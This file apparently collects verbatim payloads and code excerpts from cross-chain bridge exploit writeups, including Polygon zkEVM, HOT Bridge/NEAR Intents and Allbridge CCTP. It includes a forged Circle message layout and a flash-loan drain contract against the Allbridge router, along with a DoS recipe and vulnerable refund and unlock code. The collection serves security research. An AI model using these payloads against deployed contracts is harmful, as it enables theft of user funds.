# Payloads — cross chain bridge

_Verbatim payload / request patterns extracted from findings in this repo. Nothing invented._


## 1. Polygon zkEVM: reverted non-free claim txs mark deposit counts and block L1→L2 claims (Immunefi)
- Researcher: @0xiczc
- Post: https://x.com/0xiczc/status/1662090451493740545
- Sources: `posts/0xiczc/2023-05-26-1662090451493740545.md`, `writeups/0xiczc/certik-evm-cosmos-convergence-part-2.md`, `writeups/0xiczc/evmos-advisory-GHSA-3fp5-2xwh-fxm6.md`, `writeups/0xiczc/polygon-zkevm-node-pr-2048.md`

```
Submit a non-free (gas>0) claim tx that reverts: it falls into the else branch, is pooled and marks its deposit count used, blocking the legitimate L1->L2 claim and DoSing the sequencer
```

## 2. 🔬 HOT Bridge / NEAR Intents $3.86M Exploit Analysis
- Source: `telegram writeups (verbatim excerpts)`

```
let requested_refund = requested_refund.unwrap_or(*deposited);
let balance_left = receiver.token_balances.amount_for(&token_id);
let refund_amount = balance_left.min(requested_refund);
```

## 3. 🔬 HOT Bridge / NEAR Intents $3.86M Exploit Analysis
- Source: `telegram writeups (verbatim excerpts)`

```
let refund_amount = requested_refund.min(*deposited).min(balance_left);
```

## 4. 🌉 Allbridge CCTP Router Drained for $191K via Forged Circle Message
- Source: `telegram writeups (verbatim excerpts)`

```
version           0x00000001
sourceDomain      7            (Polygon)
destinationDomain 6            (Base)
sender            0x2419…360e  (attacker EOA on Polygon)
recipient         0xb6fb…16c0  (attacker contract on Base, NOT Circle's TokenMessenger)
destinationCaller 0xf9b7…b577  (Allbridge's messenger, so only it can redeem)
--- body ---
burnToken         0x0
mintRecipient     0x0
amount            0xe8d4a51000 (1,000,000 USDC)
messageSender     0xdac2…ae5c  (copied from remoteTokenMessengers[5])
maxFee            0
feeExecuted       0
hookData          0xe15a0288…c52e
```

## 5. 🌉 Allbridge CCTP Router Drained for $191K via Forged Circle Message
- Source: `telegram writeups (verbatim excerpts)`

```
bytes32 messageHash =
    _calculateMessageHash(_nonce, recipient, destinationToken, normalizedAmount, sourceChain, CHAIN_ID);
require(!usedMessages[messageHash], "Message already used");
uint256 receivedAmount = ITokenMessenger(tokenMessengersAddr).receivedTokenAmount(messageHash);
require(receivedAmount > 0, "Message not received");        // the only solvency test
usedMessages[messageHash] = true;
uint256 actualAmount   = _denormalize(normalizedAmount, _getDecimals(intermediaryToken));
uint256 fee            = (actualAmount * feeBp) / BP_DENOMINATOR;
uint256 amountAfterFee = actualAmount - fee;
withdrawableAmount[intermediaryToken] += (receivedAmount - amountAfterFee);
IERC20(intermediaryToken).safeTransfer(recipientAddr, amountAfterFee);
```

## 6. 🌉 Allbridge CCTP Router Drained for $191K via Forged Circle Message
- Source: `telegram writeups (verbatim excerpts)`

```
// run(1_000_000): declared value is 1e12 in USDC units
function run(uint256 target) external {
    uint256 amount     = target * 1e6;                      // 1e12 = 1,000,000 USDC
    uint256 routerBal  = USDC.balanceOf(ROUTER);
    if (routerBal < amount) {
        // borrow only the shortfall
        AAVE_POOL.flashLoanSimple(address(this), USDC, amount - routerBal, abi.encode(amount), 0);
    } else {
        _redeem(amount);
    }
}
function executeOperation(address asset, uint256 amount, uint256 premium, address, bytes calldata params)
    external returns (bool)
{
    require(msg.sender == address(AAVE_POOL));
    IERC20(asset).transfer(ROUTER, amount);                 // top the router up to 1,000,000
    _redeem(abi.decode(params, (uint256)));                 // take 999,000 back out
    IERC20(asset).approve(address(AAVE_POOL), amount + premium);
    return true;
}
function _redeem(uint256 amount) internal {
    Router(ROUTER).receiveToken(
        amount * 1000,                                      // 1e15 normalized
        12345, 12345, bytes32(USDC), bytes32(address(this)),
        address(0), MESSENGER, 0
    );
}
```

## 7. 📉 $16M Lost Across 5 Web3 Exploits
- Source: `telegram writeups (verbatim excerpts)`

```
function unlockToken(uint256 tokenId) public nonPayable {
    require(_increaseLockTime[msg.sender][tokenId].field0_0_0);  // locker exists
    require(_increaseLockTime[msg.sender][tokenId].field0_1_1);  // tokens are locked
    require(_increaseLockTime[msg.sender][tokenId].field2);       // amount > 0
    if (block.timestamp > _increaseLockTime[msg.sender][tokenId].field3) {
        _increaseLockTime[msg.sender][tokenId].field0_1_1 = 0;
    }
    v0, v1 = _increaseLockTime[msg.sender][tokenId].field5_0_19.balanceOf(this);
    require(v1 >= _increaseLockTime[msg.sender][tokenId].field2);
    v2, v3 = _increaseLockTime[msg.sender][tokenId].field5_0_19.transfer(
        msg.sender, _increaseLockTime[msg.sender][tokenId].field2
    );
}
```
